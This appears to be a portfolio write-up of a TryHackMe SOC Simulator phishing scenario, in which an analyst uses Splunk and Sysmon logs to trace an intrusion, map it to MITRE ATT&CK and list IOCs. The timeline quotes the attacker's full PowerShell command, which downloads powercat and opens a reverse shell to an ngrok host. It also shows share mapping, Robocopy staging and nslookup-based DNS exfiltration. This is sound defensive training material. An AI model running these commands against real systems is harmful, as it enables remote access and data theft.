# SOC Simulator: Phishing Unfolding (Splunk)

Alert triage and incident investigation in the TryHackMe **SOC Simulator**, scenario **"Phishing Unfolding"**, worked as a Tier 1 SOC analyst with **Splunk** as the SIEM.

> No flags or scored answers are published here. The one log line that contains the scenario flag is blacked out in the screenshots.

## At a glance

| | |
|---|---|
| Role | SOC Analyst, Tier 1 |
| Tools | Splunk (SPL), Sysmon data, email gateway logs, TryDetectThis (threat intel), case reports |
| Alerts in the queue | ~32 (phishing, process, execution) |
| Outcome | One confirmed intrusion (phishing → reverse shell → data theft over DNS), escalated; noise alerts closed as false positives with evidence |
| Time from attachment opened to data leaving the network | **about 5 minutes** |
| My investigation time | **about 75 minutes** for the whole queue (TryHackMe estimate for the scenario: 1–2 hours). Goal for the next run: under 60 minutes with every alert investigated before closing |

## The incident in one picture

```
23:25  Phishing email  ──►  23:46  User opens ZIP  ──►  23:46  Reverse shell (powercat → ngrok)
       john@hatmakereurope.xyz      Outlook → Explorer         PowerShell, fileless (IEX)
                                                                      │
23:51  DNS exfiltration  ◄──  23:50  Robocopy staging  ◄──  23:49  net use Z: \\FILESRV-01\SSF-FinancialRecords
       nslookup <base64>.haz4rdw4re.io     ...\downloads\exfiltration        (financial share)
```

## Timeline (win-3450, user michael.ascot)

| Time | Event | MITRE ATT&CK |
|---|---|---|
| 23:25:58 | Email "FINAL NOTICE: Overdue Payment" with `ImportantInvoice-Febrary.zip`, delivered only to michael.ascot | T1566.001 Spearphishing Attachment |
| 23:46:05 | OUTLOOK.EXE activity | |
| 23:46:16 | explorer.exe opens the attachment | T1204.002 User Execution |
| 23:46:17 | `powershell -c "IEX(New-Object System.Net.WebClient).DownloadString('…/powercat.ps1'); powercat -c 2.tcp.ngrok.io -p 19282 -e powershell"` | T1059.001 PowerShell, T1105 Ingress Tool Transfer, T1572 Protocol Tunneling |
| 23:49:23 | `net use Z: \\FILESRV-01\SSF-FinancialRecords` | T1039 Data from Network Shared Drive |
| 23:50:10 | `Robocopy . C:\Users\michael.ascot\downloads\exfiltration /E` | T1074.001 Local Data Staging |
| 23:50:21 | `net use Z: /delete` | T1070 Indicator Removal |
| 23:51:08–24 | Many `nslookup <Base64 chunk>.haz4rdw4re.io` (chunks start with `UEsDB`, the ZIP header) | T1560 Archive Collected Data, T1132.001 Data Encoding, T1048.003 Exfiltration over DNS |

## Indicators of compromise

| Type | Value |
|---|---|
| Sender | `john@hatmakereurope.xyz` |
| Attachment | `ImportantInvoice-Febrary.zip` |
| C2 | `2.tcp.ngrok.io:19282` |
| Tool download | `https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1` |
| Exfil domain | `haz4rdw4re.io` |
| Host / user | `win-3450` / `michael.ascot` |
| Parent process | `powershell.exe` PID 3728 |
| Staging folder | `C:\Users\michael.ascot\downloads\exfiltration\` |

## Verdicts

| Alert group | Verdict | Why |
|---|---|---|
| Spam emails (inheritance lure, "grow your hat business", …) | False positive | No attachment or URL, clean reputation, no user interaction or follow-up activity |
| Phishing email with `.zip` | **True positive, escalated** | Urgency + legal threat, misspelled file name, `.xyz` sender, and execution on the host right after |
| `net.exe`, `Robocopy.exe`, `nslookup.exe` from PowerShell 3728 | **True positive, escalated** | Same parent process, same host, part of one attack chain |
| `WUDFHost.exe` ← `services.exe`, `taskhostw.exe KEYROAMING` ← `svchost.exe`, `sethc.exe /AccessibilitySoundAgent` ← `AtBroker.exe` | False positive | Signed Windows binaries in System32 with their expected parents, on unrelated hosts, no suspicious children |

Full write-ups: [case-reports.md](case-reports.md) · Saved searches: [queries.md](queries.md) · Attacks and defenses: [attacks-and-defenses.md](attacks-and-defenses.md) · What I got wrong: [lessons-learned.md](lessons-learned.md)

## Screenshots

| | |
|---|---|
| Alert 1000, spam email | ![](screenshots/01-alert-1000-spam-email.png) |
| Threat intel on the sender domain | ![](screenshots/02-trydetectthis-domain-clean.png) |
| Domain history in the SIEM | ![](screenshots/03-domain-history-in-siem.png) |
| Phishing email reached one user only | ![](screenshots/04-phishing-email-single-recipient.png) |
| Victim's inbox | ![](screenshots/05-victim-inbox.png) |
| Host timeline | ![](screenshots/06-host-timeline-win-3450.png) |
| Outlook → Explorer → PowerShell | ![](screenshots/07-outlook-explorer-powershell.png) |
| Share mapping and Robocopy staging | ![](screenshots/08-share-mapping-and-robocopy-staging.png) |
| DNS exfiltration (flag line redacted) | ![](screenshots/09-dns-exfiltration-nslookup-REDACTED.png) |
| One exfiltration event | ![](screenshots/10-nslookup-event-detail.png) |
| False-positive check by parent PID | ![](screenshots/11-false-positive-parent-pid-check.png) |
| Case report | ![](screenshots/12-case-report.png) |

## Skills shown

Alert triage · Splunk SPL · Sysmon process analysis (parent/child, PIDs, working directory) · phishing analysis · threat intel lookups · attack-chain reconstruction · MITRE ATT&CK mapping · IOC extraction · escalation decisions · case report writing.
